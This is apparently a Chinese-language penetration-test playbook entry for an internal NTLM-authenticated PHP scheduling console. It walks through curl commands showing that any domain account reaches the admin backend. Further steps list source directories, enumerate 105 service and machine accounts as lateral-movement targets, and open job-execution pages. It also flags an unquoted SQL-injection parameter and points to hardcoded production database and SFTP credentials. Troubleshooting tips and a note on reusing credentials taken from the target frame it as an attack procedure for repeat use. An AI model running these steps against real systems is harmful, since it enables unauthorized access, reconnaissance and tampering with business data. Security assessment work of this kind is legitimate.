# 接口调度管理台：只做 NTLM 域认证，应用层零授权（任意域账号即进后台）

## 一句话
管理台的「认证」完全交给 Windows NTLM（IIS 或 Apache + mod_auth_sspi）。一旦 AD 认证通过，
PHP 侧**不存在任何角色/权限/资源归属判断**：任何普通域账号（哪怕没被分配任何 transfer 作业）
都能进入后台、看目录列表、枚举全部调度身份、直接打开作业驱动页面。

## 前置条件
1. 网络可达 `<APP_HOST>:8090`（内网直连，或经 SOCKS5 / 端口转发 / 跳板）。
2. **任一有效域账号**即可，不要求域管，不要求业务授权（本环境用的是无 transfer 分配的服务账号）。
3. 目标允许 NTLM 认证（仅 Kerberos-only 时此法失效）。
4. 本机若挂 HTTP 代理，curl 必须加 `--noproxy '*'`，否则会拿到代理页的假 200。

## 步骤 1：确认认证语义（NTLM，无表单登录）
```bash
# 匿名
curl -sS -i "http://<APP_HOST>:8090/"
# 期望：HTTP/1.1 401 Unauthorized
#       WWW-Authenticate: NTLM

# 带域账号做 NTLM
curl -sS -i --ntlm -u 'DOMAIN\user:pass' "http://<APP_HOST>:8090/"
```
**判据**：`200 OK`，body 里出现 `Usuario: <B><user></B>` 与 `Transferencias habilitadas:`。
**关键点**：`Transferencias habilitadas` 是**空表**也照样返回 200 和后台界面 ——
「该账号一个作业都没分到，却已经站在管理台里」就是「无应用级授权」最直接的证据。

> 反向对照：如果账号口令对 AD 无效，会在收到 NTLM Type-2 之后仍然 401。
> 那是**口令/锁定问题**，不是「没有权限」，不要据此判死。

## 步骤 2：目录列表开启 → 泄漏源码文件名与目录结构
```bash
curl -sS -i --ntlm -u 'DOMAIN\user:pass' "http://<APP_HOST>:8090/Administracion/"
curl -sS -i --ntlm -u 'DOMAIN\user:pass' "http://<APP_HOST>:8090/Administracion/php/"
```
**判据**：`200` + HTML 目录索引。实测列出：
- `/Administracion/`：`cabecera.php`、`ejecutar.php`、`globales.php`、`vercarpeta.php`、
  `detalle.php`、`descargararchivo.php`，以及 `bck/`、`tmp/`、`Prueba/`
- `/Administracion/php/`：`conexion.php`、`buscar.php`、`editar.php`、`index_.php`、
  `tabla.php`、`formulario.php`、`pie.php`

拿到文件名后就不必再爆破，直接按名打，并可直接下载源码文件做白盒审计。

## 步骤 3：枚举全部调度身份（服务账号 + 机器账号）
```bash
curl -sS --ntlm -u 'DOMAIN\user:pass' "http://<APP_HOST>:8090/Administracion/ver.php"
```
**判据**：`200`，表格完整输出 `idUsuario` / `nombre` 全量行（实测 **105 行**），
每行带 `editar.php?id=` / `eliminar` 之类的操作链接。

实测包含：
- 服务账号（如 `id=37 srvinter`）
- **机器账号**（形如 `id=105 <HOSTNAME>$`）

机器账号出现在业务用户表里，说明该表就是调度作业的「身份白名单」，
也意味着可用它做横向目标清单（服务账号命名规律、AD 主机名一次性拿齐）。

## 步骤 4：直达作业驱动页面（无 ACL 拦截）
```bash
curl -sS -i --ntlm -u 'DOMAIN\user:pass' "http://<APP_HOST>:8090/detalle.php?tran=88"
```
**判据**：`200`，页面渲染 `Usuario:` 与 `Id de la Transferencia:`。
无该 transfer 权限时 `Id de la Transferencia` 为空，但**页面本身不被拦截**（不是 302/403）。
同目录的 `ejecutar.php` 是作业驱动入口，同样无需额外授权即可到达。

## 攻击面（源码侧观察，本条未做实弹验证）
`ejecutar.php` / `detalle.php` 里：
```sql
select ... from transferencias t
join usuarios u on ...
where u.nombre='${user}'
  and t.idTransferencia=${param_idTransferencia}
```
- `${user}` 取自 Windows NTLM 身份（`$_SERVER['AUTH_USER']` 或等价变量）
- `${param_idTransferencia}` **直接来自请求参数**（`?tran=88`），没有引号包裹、没有过滤
→ 明确的 SQL 注入候选点。

同站 `globales.php` 另有明文 MySQL 生产库口令与两组 `sftp://` 传输账号
（内部文件服务器 + 清算通道），详见同靶标另一条目
`interfaces-globales-hardcoded-mysql-sftp-cred-smb-read`。
两者叠加 = 对「接口作业定义 + 投递通道」的完整读/改面。

## 失败时的常见原因
- **一直 401**：NTLM 握手没走完。确认用的是 `--ntlm` 且账号是 `DOMAIN\user`
  形式（bash 里用单引号，反斜杠不要被转义）。仅提供口令、不带域时常常失败。
- **Type2 后仍 401**：账号口令错 / 已锁定 / 已禁用，与授权无关，换号重试。
- **换号后 302/403**：目标后来加了应用层鉴权或 IIS 授权规则。此时要另找一个
  **同样没有 transfer 分配**的低权账号复核；若仍被拦，本条结论对该时点不成立。
- **200 但内容是代理页 / 登录页**：本机代理污染。加 `--noproxy '*'`，
  Python 侧 `trust_env=False`。
- **目录列表 403 但 php 文件能读**：目录浏览关掉了，但文件仍可直接 GET，
  改用文件名清单逐个请求。

## 证伪条件
换第三个同样无 transfer 分配的低权域账号，访问 `/Administracion/` 与 `ver.php`
得到 302 / 403 / 空表 → 「无应用级授权」不成立，本条按失效处理。

## 证据要点（脱敏）
- 目标：`http://interfaces.<DOMAIN>:8090`（`<APP_HOST>` / SRVAPLIC03）
- 认证：一个普通域服务账号 `<DOMAIN>\<svc_user>`，**非管理员、无任何 transfer 分配**
- 回显：
  - `GET /` → `200`，`Usuario: <B><svc_user></B>`，`Transferencias habilitadas:`（空表）
  - `GET /Administracion/` → `200` 目录列表
  - `GET /Administracion/php/` → `200`，`conexion.php` 等源码文件名
  - `GET /Administracion/ver.php` → `200`，`usuarios` 105 行（含 `srvinter`、`<HOSTNAME>$`）+ 编辑/删除链接
  - `GET /detalle.php?tran=88` → `200`，`Usuario:` / `Id de la Transferencia:`（空）
- 源码（SMB 只读）：未见任何角色判断；`tran` 未加引号拼接进 SQL
- 口令、凭据一律 `<REDACTED>`，复用时从目标自身配置/域内获取，勿抄本条